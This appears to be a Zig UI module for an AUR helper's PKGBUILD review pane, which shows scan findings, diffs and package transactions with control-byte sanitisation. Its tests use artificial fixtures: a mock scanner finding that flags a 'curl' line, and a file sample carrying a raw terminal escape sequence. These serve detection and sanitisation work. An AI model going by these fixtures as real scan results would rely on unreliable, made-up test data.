const action_row = @import("components/action_row.zig");
const error_copy = @import("../i18n/error_copy.zig");
const styles = @import("components/styles.zig");
const std = @import("std");
const Allocator = std.mem.Allocator;
const Border = @import("components/border.zig");
const vaxis = @import("vaxis");
const vxfw = vaxis.vxfw;
const commands = @import("../commands.zig");
const operation = @import("../services/shelly_operation.zig");
const highlight = @import("components/source_highlight.zig");
const PkgBuild = @import("../models/pkgbuild.zig").PkgBuild;
const translations = @import("../services/translations.zig");
const copy = @import("../i18n/copy.zig");
const detail_format = @import("components/detail_format.zig");

// Only unwrap the CLI's known diff presentation tags; source files remain literal.
fn diffText(line: []const u8) []const u8 {
    for ([_][]const u8{ "[green]", "[red]", "[white]" }) |tag| {
        if (std.mem.startsWith(u8, line, tag) and std.mem.endsWith(u8, line, "[/]")) return line[tag.len .. line.len - 3];
    }
    return line;
}

test "CLI diff color wrappers become literal diff text" {
    try std.testing.expectEqualStrings("+ pkgver=2", diffText("[green]+ pkgver=2[/]"));
    try std.testing.expectEqualStrings("- pkgver=1", diffText("[red]- pkgver=1[/]"));
    try std.testing.expectEqualStrings("  unchanged", diffText("[white]  unchanged[/]"));
    try std.testing.expectEqualStrings("[unknown]literal[/]", diffText("[unknown]literal[/]"));
}

fn roleLabel(role: []const u8) []const u8 {
    const labels = .{
        .{ "requested", translations._("Requested packages") },
        .{ "dependency", translations._("Dependencies") },
        .{ "runtime_dependency", translations._("Runtime dependencies") },
        .{ "build_dependency", translations._("Build dependencies") },
        .{ "check_dependency", translations._("Check dependencies") },
        .{ "optional_dependency", translations._("Optional dependencies") },
    };
    inline for (labels) |pair| if (std.mem.eql(u8, role, pair[0])) return pair[1];
    return role;
}

pub const Document = struct {
    arena: std.heap.ArenaAllocator,
    lines: []const []const u8,
    rows: []const Row,

    const Builder = struct {
        lines: std.ArrayList([]const u8) = .empty,
        metadata: std.ArrayList(Metadata) = .empty,
        incomplete: bool = false,
    };
    const Metadata = struct { kind: highlight.Kind, prefix: usize = 0, reset: bool = false, style: ?vaxis.Style = null };
    fn append(alloc: std.mem.Allocator, builder: *Builder, text: []const u8, metadata: Metadata) !void {
        if (builder.lines.items.len >= 100_000) {
            builder.incomplete = true;
            return;
        }
        try builder.lines.append(alloc, text);
        try builder.metadata.append(alloc, metadata);
    }
    fn finish(arena: *std.heap.ArenaAllocator, builder: *Builder) !Document {
        const alloc = arena.allocator();
        if (builder.incomplete) {
            try builder.lines.insert(alloc, 0, translations._("Some content could not be displayed. Review the full source before approving."));
            try builder.metadata.insert(alloc, 0, .{ .kind = .plain, .style = .{ .fg = .{ .index = 3 }, .bold = true } });
        }
        const lines = try builder.lines.toOwnedSlice(alloc);
        const rows = try alloc.alloc(Row, lines.len);
        var state: highlight.State = .{};
        var budget: usize = 200_000;
        for (lines, builder.metadata.items, rows) |text, metadata, *item| {
            if (metadata.reset) state = .{};
            const spans = if (metadata.style) |style| blk: {
                const styled = try alloc.alloc(vxfw.RichText.TextSpan, 1);
                styled[0] = .{ .text = text, .style = style };
                break :blk styled;
            } else try highlight.highlight(alloc, text, metadata.prefix, metadata.kind, &state, &budget);
            item.* = .{ .prefix = metadata.prefix, .spans = spans };
        }
        return .{ .arena = arena.*, .lines = lines, .rows = rows };
    }

    pub fn fromDiff(allocator: std.mem.Allocator, text: []const u8) !Document {
        return fromText(allocator, text, .diff, translations._("The files are identical."));
    }

    pub fn fromFile(allocator: std.mem.Allocator, text: []const u8) !Document {
        return fromText(allocator, text, .plain, translations._("This file is empty."));
    }

    fn fromText(allocator: std.mem.Allocator, text: []const u8, kind: highlight.Kind, empty_message: []const u8) !Document {
        var arena = std.heap.ArenaAllocator.init(allocator);
        errdefer arena.deinit();
        var lines: Builder = .{};
        var remaining: usize = 8 * 1024 * 1024;
        if (text.len == 0) {
            try prose(arena.allocator(), &lines, empty_message, &remaining);
        } else try sourceStyled(arena.allocator(), &lines, text, &remaining, kind);
        return finish(&arena, &lines);
    }

    pub fn init(allocator: std.mem.Allocator, builds: []const PkgBuild) !Document {
        if (builds.len == 0) return error.NoPkgbuildData;
        var arena = std.heap.ArenaAllocator.init(allocator);
        errdefer arena.deinit();
        const alloc = arena.allocator();
        var lines: Builder = .{};
        var remaining: usize = 2 * 1024 * 1024;
        for (builds) |build| {
            if (build.Scan) |scan| {
                const warnings = try alloc.alloc(operation.Warning, scan.findings.len);
                for (scan.findings, warnings) |finding, *warning| warning.* = .{
                    .Tool = finding.tool,
                    .Hook = finding.hook,
                    .Severity = finding.severity,
                    .Message = finding.message,
                    .MatchedLine = finding.matched_line,
                };
                try scanReview(alloc, &lines, warnings, true, &remaining);
            }
            if (build.PkgBuild) |content| {
                try sourceStyled(alloc, &lines, content, &remaining, .shell);
            } else {
                const message = try copy.format(alloc, translations._("PKGBUILD unavailable for {s}."), &.{.{ .str = build.Name }});
                try source(alloc, &lines, message, &remaining);
            }
            if (build.Scan) |scan| {
                for (scan.related_files) |file| {
                    try section(alloc, &lines, file.name, &remaining);
                    try sourceStyled(alloc, &lines, file.content, &remaining, highlight.fileKind(file.name, file.content));
                }
            }
        }
        return finish(&arena, &lines);
    }

    pub fn fromQuestionForAction(allocator: std.mem.Allocator, question: operation.Question, action: operation.Action, display: detail_format.FileSizeDisplay) !Document {
        var arena = std.heap.ArenaAllocator.init(allocator);
        errdefer arena.deinit();
        const alloc = arena.allocator();
        var lines: Builder = .{};
        var remaining: usize = 2 * 1024 * 1024;
        switch (question) {
            .pkgbuild => |review| {
                try scanReview(alloc, &lines, review.warnings, review.scan_reported, &remaining);
                // Install reviews show source; upgrades show CLI-computed changes.
                if (action == .upgrade and review.diff_lines.len > 0) {
                    var diff_size: usize = 0;
                    for (review.diff_lines) |line| {
                        if (line.len +| 1 > remaining -| diff_size) {
                            diff_size = remaining + 1;
                            break;
                        }
                        diff_size += line.len + 1;
                    }
                    if (diff_size > remaining) {
                        lines.incomplete = true;
                        try source(alloc, &lines, translations._("[diff omitted: display limit]"), &remaining);
                    } else {
                        const diff = try alloc.alloc([]const u8, review.diff_lines.len);
                        for (review.diff_lines, diff) |line, *plain| plain.* = diffText(line);
                        try sourceStyled(alloc, &lines, try std.mem.join(alloc, "\n", diff), &remaining, .diff);
                    }
                } else {
                    if (action == .upgrade and review.old_pkgbuild.len > 0)
                        try section(alloc, &lines, translations._("No diff supplied; showing the proposed PKGBUILD."), &remaining);
                    try sourceStyled(alloc, &lines, review.new_pkgbuild, &remaining, .shell);
                }
                for (review.source_files) |file| {
                    try section(alloc, &lines, file.name, &remaining);
                    try sourceStyled(alloc, &lines, file.content, &remaining, highlight.fileKind(file.name, file.content));
                }
            },
            .yes_no => |request| {
                if (action == .purify) {
                    try prose(alloc, &lines, request.question_text, &remaining);
                    for (request.arguments) |target| try prose(alloc, &lines, target, &remaining);
                } else {
                    try source(alloc, &lines, request.question_text, &remaining);
                    for (request.arguments) |argument| try source(alloc, &lines, argument, &remaining);
                }
            },
            .transaction => |request| {
                try prose(alloc, &lines, request.question_text, &remaining);
                for (request.packages, 0..) |first, index| {
                    var seen = false;
                    for (request.packages[0..index]) |previous| {
                        if (std.mem.eql(u8, previous.role, first.role)) {
                            seen = true;
                            break;
                        }
                    }
                    if (seen) continue;
                    var count: usize = 0;
                    for (request.packages) |pkg| if (std.mem.eql(u8, pkg.role, first.role)) {
                        count += 1;
                    };
                    try append(alloc, &lines, "", .{ .kind = .plain });
                    const heading = try std.fmt.allocPrint(alloc, "{s} ({d})", .{ roleLabel(first.role), count });
                    try append(alloc, &lines, try displayText(alloc, &lines, heading, &remaining), .{ .kind = .heading });
                    for (request.packages) |pkg| {
                        if (!std.mem.eql(u8, pkg.role, first.role)) continue;
                        const origin = if (std.mem.eql(u8, pkg.source, "aur")) "AUR" else pkg.repository orelse pkg.source;
                        const text = try std.fmt.allocPrint(alloc, "• {s}{s}{s}  [{s}]", .{
                            pkg.name, if (pkg.version != null and pkg.version.?.len > 0) "  " else "", pkg.version orelse "", origin,
                        });
                        try prose(alloc, &lines, text, &remaining);
                    }
                }
                for (request.migrations) |migration| {
                    const text = try copy.format(alloc, translations._("Migration: {s0} → {s1} ({s2})"), &.{ .{ .str = migration.path }, .{ .str = migration.destination }, .{ .str = migration.origin } });
                    try prose(alloc, &lines, text, &remaining);
                }
                if (request.total_download_size) |size| {
                    try prose(alloc, &lines, try copy.format(alloc, translations._("Download: {s}"), &.{.{ .str = try detail_format.formatSizeDisplay(alloc, display, @as(i128, size)) }}), &remaining);
                }
                if (request.net_installed_size) |size| {
                    try prose(alloc, &lines, try copy.format(alloc, translations._("Installed size change: {s}"), &.{.{ .str = try detail_format.formatSizeDisplay(alloc, display, @as(i128, size)) }}), &remaining);
                }
            },
            inline .select_one, .select_many => |request| {
                try prose(alloc, &lines, request.prompt, &remaining);
                for (request.options) |option| {
                    try append(alloc, &lines, "", .{ .kind = .plain });
                    const text = try std.fmt.allocPrint(alloc, "{d}: {s}{s}{s}", .{
                        option.index,                                                    option.name,
                        if (option.is_installed) translations._(" [installed]") else "", if (option.is_selected) translations._(" [selected]") else "",
                    });
                    try prose(alloc, &lines, text, &remaining);
                    if (option.description.len > 0)
                        try prose(alloc, &lines, try std.fmt.allocPrint(alloc, "  {s}", .{option.description}), &remaining);
                }
            },
        }
        return finish(&arena, &lines);
    }

    pub fn deinit(self: *Document) void {
        self.arena.deinit();
        self.* = undefined;
    }

    fn section(alloc: std.mem.Allocator, lines: *Builder, title: []const u8, remaining: *usize) !void {
        try append(alloc, lines, "", .{ .kind = .heading });
        const safe = try displayText(alloc, lines, title, remaining);
        try append(alloc, lines, try std.fmt.allocPrint(alloc, "── {s} ──", .{safe}), .{ .kind = .heading });
    }

    fn findingStyle(severity: []const u8) vaxis.Style {
        return .{ .bold = true, .fg = .{ .index = if (std.ascii.eqlIgnoreCase(severity, "Critical")) @as(u8, 1) else if (std.ascii.eqlIgnoreCase(severity, "Info")) @as(u8, 6) else @as(u8, 3) } };
    }

    fn scanReview(alloc: Allocator, lines: *Builder, warnings: []const operation.Warning, reported: bool, remaining: *usize) !void {
        var critical: usize = 0;
        var has_warning = false;
        for (warnings) |finding| {
            if (std.ascii.eqlIgnoreCase(finding.Severity, "Critical")) critical += 1 else if (!std.ascii.eqlIgnoreCase(finding.Severity, "Info")) has_warning = true;
        }
        const summary = if (warnings.len > 0) blk: {
            const findings = try copy.countPlural(alloc, "{d} finding", "{d} findings", warnings.len, &.{});
            if (critical > 0) {
                const critical_findings = try copy.countPlural(alloc, "{d} critical finding", "{d} critical findings", critical, &.{});
                break :blk try std.fmt.allocPrint(alloc, "{s}: {s}, {s}.", .{ translations._("Security scan"), findings, critical_findings });
            }
            break :blk try std.fmt.allocPrint(alloc, "{s}: {s}.", .{ translations._("Security scan"), findings });
        } else if (reported) translations._("Security scan: no findings reported by the CLI.") else translations._("Security scan: results not supplied by the CLI.");
        const style: vaxis.Style = if (warnings.len > 0) findingStyle(if (critical > 0) "Critical" else if (has_warning) "Warning" else "Info") else if (reported) .{ .fg = .{ .index = 2 }, .bold = true } else styles.emphasis;
        try append(alloc, lines, try displayText(alloc, lines, summary, remaining), .{ .kind = .plain, .style = style });
        for (warnings) |finding| {
            try append(alloc, lines, "", .{ .kind = .plain });
            const title = try std.fmt.allocPrint(alloc, "[{s}] {s} — {s}", .{
                if (finding.Severity.len > 0) finding.Severity else translations._("Finding"),
                if (finding.Tool.len > 0) finding.Tool else translations._("Scanner"),
                if (finding.Hook.len > 0) finding.Hook else translations._("PKGBUILD"),
            });
            try append(alloc, lines, try displayText(alloc, lines, title, remaining), .{ .kind = .plain, .style = findingStyle(finding.Severity) });
            if (finding.Message.len > 0) try prose(alloc, lines, finding.Message, remaining);
            if (finding.MatchedLine.len > 0) try prose(alloc, lines, try std.fmt.allocPrint(alloc, "{s}: {s}", .{ translations._("Matched"), finding.MatchedLine }), remaining);
        }
        try append(alloc, lines, "", .{ .kind = .plain });
    }

    fn prose(alloc: std.mem.Allocator, lines: *Builder, text: []const u8, remaining: *usize) !void {
        var iterator = std.mem.splitScalar(u8, text, '\n');
        while (iterator.next()) |line| {
            if (lines.lines.items.len >= 100_000) {
                lines.incomplete = true;
                break;
            }
            try append(alloc, lines, try displayText(alloc, lines, line, remaining), .{ .kind = .plain });
        }
    }

    fn source(alloc: std.mem.Allocator, lines: *Builder, text: []const u8, remaining: *usize) !void {
        return sourceStyled(alloc, lines, text, remaining, .plain);
    }

    fn sourceStyled(alloc: std.mem.Allocator, lines: *Builder, text: []const u8, remaining: *usize, kind: highlight.Kind) !void {
        if (text.len > remaining.*) {
            lines.incomplete = true;
            return append(alloc, lines, translations._("[source omitted: display limit]"), .{ .kind = .plain });
        }
        var iterator = std.mem.splitScalar(u8, text, '\n');
        var number: usize = 1;
        while (iterator.next()) |line| : (number += 1) {
            if (lines.lines.items.len >= 100_000) {
                lines.incomplete = true;
                break;
            }
            const safe = try displayText(alloc, lines, line, remaining);
            const prefix = try std.fmt.allocPrint(alloc, "{d: >5} │ ", .{number});
            try append(alloc, lines, try std.mem.concat(alloc, u8, &.{ prefix, safe }), .{ .kind = kind, .prefix = prefix.len, .reset = number == 1 });
        }
    }

    fn displayText(alloc: std.mem.Allocator, lines: *Builder, text: []const u8, remaining: *usize) ![]const u8 {
        if (text.len > remaining.*) {
            lines.incomplete = true;
            return translations._("[text omitted: display limit]");
        }
        remaining.* -= text.len;
        if (!std.unicode.utf8ValidateSlice(text)) {
            lines.incomplete = true;
            return translations._("[line omitted: invalid UTF-8]");
        }
        var out: std.ArrayList(u8) = .empty;
        for (text) |byte| {
            if (byte == '\t') {
                try out.appendSlice(alloc, "    ");
            } else if (byte < 0x20 or byte == 0x7f) {
                const hex = "0123456789abcdef";
                try out.appendSlice(alloc, &.{ '\\', 'x', hex[byte >> 4], hex[byte & 15] });
            } else try out.append(alloc, byte);
            if (out.items.len > 8192) {
                lines.incomplete = true;
                return translations._("[line omitted: display limit]");
            }
        }
        return out.toOwnedSlice(alloc);
    }
};

pub const Action = enum { close, retry, approve, decline, toggle_wrap };

fn pkgbuildFailureText(arena: Allocator, err: anyerror, detail: ?[]const u8, name: []const u8) Allocator.Error![]const u8 {
    if (detail) |text| {
        const cause = if (std.mem.indexOf(u8, text, "Package:") != null or name.len == 0)
            text
        else
            try std.fmt.allocPrint(arena, "{s}\n{s}: {s}", .{ text, translations._("Package"), name });
        return error_copy.render(arena, .{
            .component = translations._("PKGBUILD"),
            .problem = translations._("The PKGBUILD preview could not be loaded."),
            .cause = cause,
        }, true);
    }
    return error_copy.render(arena, error_copy.describe(
        translations._("PKGBUILD"),
        translations._("The PKGBUILD preview could not be loaded."),
        err,
    ), true);
}

pub const View = struct {
    back: ?*vxfw.Button = null,
    name: []const u8,
    title: ?[]const u8 = null,
    scroll: *vxfw.ScrollView,
    loading: bool,
    failure: ?anyerror,
    review: bool = false,
    cleanup_review: bool = false,
    pkgbuild_review: bool = false,
    transaction_review: bool = false,
    wrap: bool = true,
    choices: bool = false,
    choice_owner: ?*@import("../model.zig").Model = null,
    choice_list: ?*vxfw.ListView = null,
    choice_prompt: []const u8 = "",
    optional_dependencies: bool = false,
    answer_input: []const u8 = "",
    answer_error: []const u8 = "",
    scan_status: []const u8 = "",
    failure_text: ?[]const u8 = null,

    pub fn handleKey(self: View, key: vaxis.Key) ?Action {
        if (!self.choices and commands.matches(key, .toggle_wrap)) return .toggle_wrap;
        if (self.review) {
            if (self.choices) {
                if (commands.matches(key, .confirm)) return .approve;
                return null;
            }
            if (self.cleanup_review and (commands.matches(key, .cancel) or commands.matches(key, .cancel_capture))) return .decline;
            return switch (commands.review(key) orelse return null) {
                .approve => .approve,
                .decline => .decline,
            };
        }
        if (commands.closesPreview(key)) return .close;
        if (commands.refreshes(key)) return .retry;
        return null;
    }

    pub fn draw(self: View, ctx: vxfw.DrawContext) std.mem.Allocator.Error!?vxfw.SubSurface {
        const max = ctx.max.size();
        const width = @min(max.width -| 2, @as(u16, 100));
        const height = @min(max.height -| 2, @as(u16, 36));
        if (width < 20 or height < 6) return null;
        return .{
            .origin = .{ .row = @intCast((max.height - height) / 2), .col = @intCast((max.width - width) / 2) },
            .surface = try self.drawInPane(ctx.withConstraints(.{}, .{ .width = width, .height = height })),
            .z_index = 3,
        };
    }

    fn drawChoices(self: View, ctx: vxfw.DrawContext) Allocator.Error!vxfw.Surface {
        const list = self.choice_list.?;
        const surface = try list.draw(ctx);
        const owner = self.choice_owner orelse return surface;
        const rows = try ctx.arena.create(ChoiceRows);
        rows.* = .{ .owner = owner, .top = list.scroll.top, .child = .{.{ .origin = .{ .row = 0, .col = 0 }, .surface = surface }} };
        return ChoiceRows.draw(rows, ctx);
    }

    /// Shared preview/review renderer; the caller owns placement and size.
    pub fn drawInPane(self: View, ctx: vxfw.DrawContext) std.mem.Allocator.Error!vxfw.Surface {
        const size = ctx.max.size();
        const width = size.width;
        const height = size.height;
        if (width < 12 or height < 5) {
            if (self.back) |back| return drawBack(back, ctx);
            var small: vxfw.Text = .{ .text = translations._("Enlarge the pane to view this content.") };
            return small.draw(ctx);
        }
        const inner_width = width - 2;
        const inner_height = height - 2;
        const note_text = if (self.loading) "" else if (self.answer_error.len > 0) self.answer_error else self.scan_status;
        const note_height: u16 = if (note_text.len > 0) 1 else 0;
        const body_start: u16 = @intFromBool(self.back != null);
        const approve_label = if (self.choices) translations._("[Confirm]") else translations._("[Approve]");
        const decline_label = if (self.cleanup_review) translations._("[Cancel]") else translations._("[Decline]");
        const actions_width = action_row.width(ctx, .{ approve_label, decline_label }, 1);
        const actions = if (self.choice_owner) |owner| owner.settings_state.settings.expanded_mouse_support and self.review and inner_width >= action_row.labelWidth(ctx, approve_label) and inner_height >= 3 else false;
        const stack_cleanup_actions = actions and self.cleanup_review and !self.choices and inner_width < actions_width;
        const action_height: u16 = if (stack_cleanup_actions) 2 else @intFromBool(actions);
        const body_height = inner_height -| (body_start + note_height + action_height);
        var children: std.ArrayList(vxfw.SubSurface) = .empty;
        if (self.back) |back| try children.append(ctx.arena, .{
            .origin = .{ .row = 0, .col = 0 },
            .surface = try drawBack(back, ctx.withConstraints(.{}, .{ .width = inner_width, .height = 1 })),
        });
        if (self.loading or self.failure != null) {
            var text: vxfw.Text = .{ .text = if (self.failure) |err|
                try pkgbuildFailureText(ctx.arena, err, self.failure_text, self.name)
            else if (self.scan_status.len > 0)
                self.scan_status
            else
                try copy.format(ctx.arena, translations._("Fetching PKGBUILD for {s}…"), &.{.{ .str = try @import("diagnostics").sanitizeAlloc(ctx.arena, self.name) }}) };
            try children.append(ctx.arena, .{
                .origin = .{ .row = body_start, .col = 0 },
                .surface = try text.draw(ctx.withConstraints(.{}, .{ .width = inner_width, .height = body_height })),
            });
        } else if (self.choices and self.choice_list != null) {
            var prompt: vxfw.Text = .{ .text = try std.fmt.allocPrint(ctx.arena, "{f}", .{@import("diagnostics").safe(self.choice_prompt)}), .softwrap = true };
            const prompt_surface = try prompt.draw(ctx.withConstraints(.{}, .{ .width = inner_width, .height = body_height -| 1 }));
            try children.append(ctx.arena, .{ .origin = .{ .row = body_start, .col = 0 }, .surface = prompt_surface });
            try children.append(ctx.arena, .{
                .origin = .{ .row = @intCast(body_start + prompt_surface.size.height), .col = 0 },
                .surface = try self.drawChoices(ctx.withConstraints(.{}, .{ .width = inner_width, .height = body_height -| prompt_surface.size.height })),
            });
        } else if (body_height > 0) {
            try children.append(ctx.arena, .{
                .origin = .{ .row = body_start, .col = 0 },
                .surface = try self.scroll.draw(ctx.withConstraints(.{}, .{ .width = inner_width, .height = body_height })),
            });
        }
        if (note_height > 0) {
            var note: vxfw.Text = .{ .text = note_text, .softwrap = false };
            try children.append(ctx.arena, .{
                .origin = .{ .row = @min(body_start + body_height, inner_height - action_height -| 1), .col = 0 },
                .surface = try note.draw(ctx.withConstraints(.{}, .{ .width = inner_width, .height = note_height })),
            });
        }
        if (actions) {
            const buttons = @import("operation_view.zig");
            const owner = self.choice_owner.?;
            try children.append(ctx.arena, .{
                .origin = .{ .row = inner_height - action_height, .col = 0 },
                .surface = try buttons.drawActionButton(ctx, owner, approve_label, .approve),
            });
            if (!self.choices and (self.cleanup_review or inner_width >= actions_width)) try children.append(ctx.arena, .{
                .origin = .{ .row = inner_height - 1, .col = if (stack_cleanup_actions) 0 else action_row.column(ctx, .{ approve_label, decline_label }, 1, 1) },
                .surface = try buttons.drawActionButton(ctx, owner, decline_label, .decline),
            });
        }
        const content: vxfw.Surface = .{
            .widget = self.scroll.widget(),
            .size = .{ .width = inner_width, .height = inner_height },
            .buffer = &.{},
            .children = children.items,
        };
        const holder = try ctx.arena.create(FixedContent);
        holder.* = .{ .surface = content };
        const labels = [_]Border.BorderLabel{.{
            .text = if (self.review) (if (self.pkgbuild_review) translations._("PKGBUILD review") else if (self.transaction_review) translations._("Transaction review") else if (self.optional_dependencies) translations._("Optional dependencies") else if (self.choices) translations._("Dependency selection") else translations._("Operation review")) else self.title orelse try std.fmt.allocPrint(ctx.arena, "PKGBUILD — {f}", .{@import("diagnostics").safe(self.name)}),
            .alignment = .top_left,
        }};
        const border = try ctx.arena.create(Border);
        border.* = .{ .child = holder.widget(), .labels = &labels };
        const surface = try border.draw(ctx.withConstraints(
            .{ .width = width, .height = height },
            .{ .width = width, .height = height },
        ));
        return surface;
    }
};

fn drawBack(ptr: *anyopaque, ctx: vxfw.DrawContext) Allocator.Error!vxfw.Surface {
    const button: *vxfw.Button = @ptrCast(@alignCast(ptr));
    const bounds: vxfw.Size = .{ .width = @min(ctx.max.size().width, @as(u16, @intCast(ctx.stringWidth(button.label)))), .height = @min(ctx.max.size().height, 1) };
    var surface = try button.draw(ctx.withConstraints(bounds, .{ .width = bounds.width, .height = bounds.height }));
    surface.widget = .{ .userdata = button, .drawFn = drawBack, .eventHandler = backEvent };
    return surface;
}

fn backEvent(ptr: *anyopaque, ctx: *vxfw.EventContext, event: vxfw.Event) anyerror!void {
    const button: *vxfw.Button = @ptrCast(@alignCast(ptr));
    const consumed = ctx.consume_event;
    try button.handleEvent(ctx, event);
    // vxfw delivers hover and press in the same dispatch.
    if (event == .mouse_enter) ctx.consume_event = consumed;
}

const FixedContent = struct {
    surface: vxfw.Surface,
    fn widget(self: *FixedContent) vxfw.Widget {
        return .{ .userdata = self, .drawFn = draw };
    }
    fn draw(ptr: *anyopaque, _: vxfw.DrawContext) std.mem.Allocator.Error!vxfw.Surface {
        const self: *FixedContent = @ptrCast(@alignCast(ptr));
        return self.surface;
    }
};

pub const Row = struct { spans: []const vxfw.RichText.TextSpan, prefix: usize = 0 };

pub fn row(document: *const Document, index: usize) ?vxfw.Widget {
    if (index >= document.rows.len) return null;
    return rowWithWrap(document, index, true);
}

pub fn rowWithWrap(document: *const Document, index: usize, wrap: bool) ?vxfw.Widget {
    if (index >= document.rows.len) return null;
    return .{ .userdata = @ptrCast(@constCast(&document.rows[index])), .drawFn = if (wrap) drawWrappedLine else drawLine };
}

fn drawWrappedLine(ptr: *anyopaque, ctx: vxfw.DrawContext) Allocator.Error!vxfw.Surface {
    const item: *const Row = @ptrCast(@alignCast(ptr));
    const width = ctx.max.width orelse ctx.min.width;
    if (width == 0) return vxfw.Surface.init(ctx.arena, .{ .userdata = ptr, .drawFn = drawWrappedLine }, .{ .width = 0, .height = 0 });
    const prefix_width: usize = if (item.prefix > 0 and width >= 12) ctx.stringWidth(item.spans[0].text) else 0;
    var indent: usize = 0;
    for (item.spans[if (item.prefix > 0) @as(usize, 1) else 0..]) |span| {
        var done = false;
        for (span.text) |c| {
            if (c != ' ') {
                done = true;
                break;
            }
            indent += 1;
        }
        if (done) break;
    }
    indent = @min(indent, (width - prefix_width) / 3);
    var cells: std.ArrayList(vaxis.Cell) = .empty;
    try cells.appendNTimes(ctx.arena, .{}, width);
    var row_index: usize = 0;
    var col: usize = 0;
    if (prefix_width > 0) {
        var iterator = ctx.graphemeIterator(item.spans[0].text);
        while (iterator.next()) |g| {
            const text = g.bytes(item.spans[0].text);
            const size = ctx.stringWidth(text);
            cells.items[col] = .{ .char = .{ .grapheme = text, .width = @intCast(size) }, .style = item.spans[0].style };
            col += size;
        }
    }
    var word_start = true;
    for (item.spans[if (item.prefix > 0) @as(usize, 1) else 0..]) |span| {
        var iterator = ctx.graphemeIterator(span.text);
        while (iterator.next()) |g| {
            const text = g.bytes(span.text);
            const size = ctx.stringWidth(text);
            if (size == 0) continue;
            if (size > width - prefix_width) continue;
            const space = std.mem.eql(u8, text, " ");
            if (word_start and !space) {
                const start = @intFromPtr(text.ptr) - @intFromPtr(span.text.ptr);
                const rest = span.text[start..];
                const end = std.mem.indexOfScalar(u8, rest, ' ') orelse rest.len;
                const word_width = ctx.stringWidth(rest[0..end]);
                // Keep words intact when they fit a continuation row. Long
                // URLs and tokens still wrap by grapheme without losing text.
                if (word_width <= width - prefix_width - indent and col > prefix_width + indent and col + word_width > width) {
                    row_index += 1;
                    try cells.appendNTimes(ctx.arena, .{}, width);
                    col = prefix_width + indent;
                }
            }
            word_start = space;
            if (col + size > width) {
                row_index += 1;
                try cells.appendNTimes(ctx.arena, .{}, width);
                col = prefix_width + indent;
            }
            cells.items[row_index * width + col] = .{ .char = .{ .grapheme = text, .width = @intCast(size) }, .style = span.style };
            col += size;
        }
    }
    return .{ .widget = .{ .userdata = ptr, .drawFn = drawWrappedLine }, .size = .{ .width = width, .height = @intCast(row_index + 1) }, .buffer = try cells.toOwnedSlice(ctx.arena), .children = &.{} };
}

fn drawLine(ptr: *anyopaque, ctx: vxfw.DrawContext) std.mem.Allocator.Error!vxfw.Surface {
    const item: *const Row = @ptrCast(@alignCast(ptr));
    const rich = try ctx.arena.create(vxfw.RichText);
    rich.* = .{ .text = item.spans, .softwrap = false, .overflow = .clip };
    return rich.draw(ctx);
}

test "detailed PKGBUILD failures keep backend cause and package detail" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const text = try pkgbuildFailureText(arena.allocator(), error.CommandFailed,
        \\Could not complete the package search. Could not prepare the AUR checkout. Review the Git output and selected revision.
        \\
        \\Technical details: AurGitCheckoutFailed
    , "cosmoscli-git");
    try std.testing.expect(std.mem.startsWith(u8, text, "Error: [PKGBUILD] The PKGBUILD preview could not be loaded."));
    try std.testing.expect(std.mem.indexOf(u8, text, "Cause: Could not complete the package search.") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "AurGitCheckoutFailed") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "Package: cosmoscli-git") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "Next step") == null);
}

test "PKGBUILD document owns source and preserves URLs and related files" {
    const json = try std.testing.allocator.dupe(u8,
        \\[{"Name":"demo","PkgBuild":"source=(https://example.org/full/path?value=1)\n\techo hello","Scan":{"findings":[{"tool":"scanner","hook":"build","severity":"warning","message":"Inspect this","matched_line":"curl"}],"related_files":[{"name":"demo.install","content":"post_install() {}\n\u001b[31m"}]}}]
    );
    const parsed = try std.json.parseFromSlice([]PkgBuild, std.testing.allocator, json, .{ .allocate = .alloc_always });
    var document = try Document.init(std.testing.allocator, parsed.value);
    defer document.deinit();
    parsed.deinit();
    std.testing.allocator.free(json);
    const text = try std.mem.join(std.testing.allocator, "\n", document.lines);
    defer std.testing.allocator.free(text);
    try std.testing.expect(std.mem.indexOf(u8, text, "https://example.org/full/path?value=1") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "demo.install") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "[warning]") != null);
    const finding_offset = std.mem.indexOf(u8, text, "[warning]").?;
    const source_offset = std.mem.indexOf(u8, text, "source=(https://example.org").?;
    const attachment_offset = std.mem.indexOf(u8, text, "demo.install").?;
    try std.testing.expect(finding_offset < source_offset);
    try std.testing.expect(source_offset < attachment_offset);
    var matched_found = false;
    var source_found = false;
    for (document.lines, document.rows) |line, item| {
        if (std.mem.startsWith(u8, line, "Matched: curl")) {
            matched_found = true;
            try std.testing.expectEqual(@as(usize, 0), item.prefix);
        }
        if (std.mem.indexOf(u8, line, "source=(https://example.org") != null) {
            source_found = true;
            try std.testing.expect(item.prefix > 0);
            try std.testing.expect(std.mem.startsWith(u8, line, "    1 │ "));
        }
    }
    try std.testing.expect(matched_found and source_found);
    try std.testing.expect(std.mem.indexOf(u8, text, "\\x1b[31m") != null);
    try std.testing.expect(std.mem.indexOfScalar(u8, text, 0x1b) == null);
}

test "pkgbuild preview accepts null source and preserves other results" {
    const parsed = try std.json.parseFromSlice([]PkgBuild, std.testing.allocator,
        \\[{"Name":"missing","PkgBuild":null},{"Name":"available","PkgBuild":"pkgname=available"}]
    , .{});
    defer parsed.deinit();
    try std.testing.expect(parsed.value[0].PkgBuild == null);
    var document = try Document.init(std.testing.allocator, parsed.value);
    defer document.deinit();
    const text = try std.mem.join(std.testing.allocator, "\n", document.lines);
    defer std.testing.allocator.free(text);
    try std.testing.expect(std.mem.indexOf(u8, text, "PKGBUILD unavailable for missing.") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "pkgname=available") != null);
}

test "PKGBUILD document marks unavailable lines and retains surrounding source" {
    try std.testing.expectError(error.NoPkgbuildData, Document.init(std.testing.allocator, &.{}));
    const long = try std.testing.allocator.alloc(u8, 8193);
    defer std.testing.allocator.free(long);
    @memset(long, 'x');
    for ([_][]const u8{ "\xff", long }) |unavailable| {
        const source = try std.mem.concat(std.testing.allocator, u8, &.{ "pkgname=test\n", unavailable, "\npkgver=2" });
        defer std.testing.allocator.free(source);
        var document = try Document.init(std.testing.allocator, &.{.{ .Name = "test", .PkgBuild = source }});
        defer document.deinit();
        try std.testing.expect(std.mem.startsWith(u8, document.lines[0], "Some content could not be displayed."));
